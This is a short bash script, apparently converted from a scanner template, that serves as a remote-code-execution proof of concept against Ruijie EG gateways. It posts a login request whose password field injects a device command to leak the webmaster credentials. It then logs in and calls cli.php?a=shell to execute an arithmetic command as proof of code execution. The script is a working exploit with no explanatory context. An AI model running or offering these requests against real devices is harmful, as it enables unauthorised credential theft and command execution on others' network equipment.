#!/bin/bash
# Converted from pocs\ruijie-eg-cli-rce.yml

r1=$(( $RANDOM % (10000 - 8000) + 8000 ))
r2=$(( $RANDOM % (10000 - 8000) + 8000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/login.php" "Content-Type:application/x-www-form-urlencoded" "username=admin&password=admin?show+webmaster+user
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/login.php" "Content-Type:application/x-www-form-urlencoded" "username=admin&password={{password}}
"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe POST "$1/cli.php?a=shell" "notdelay=true&command=expr $r1 * $r2
"
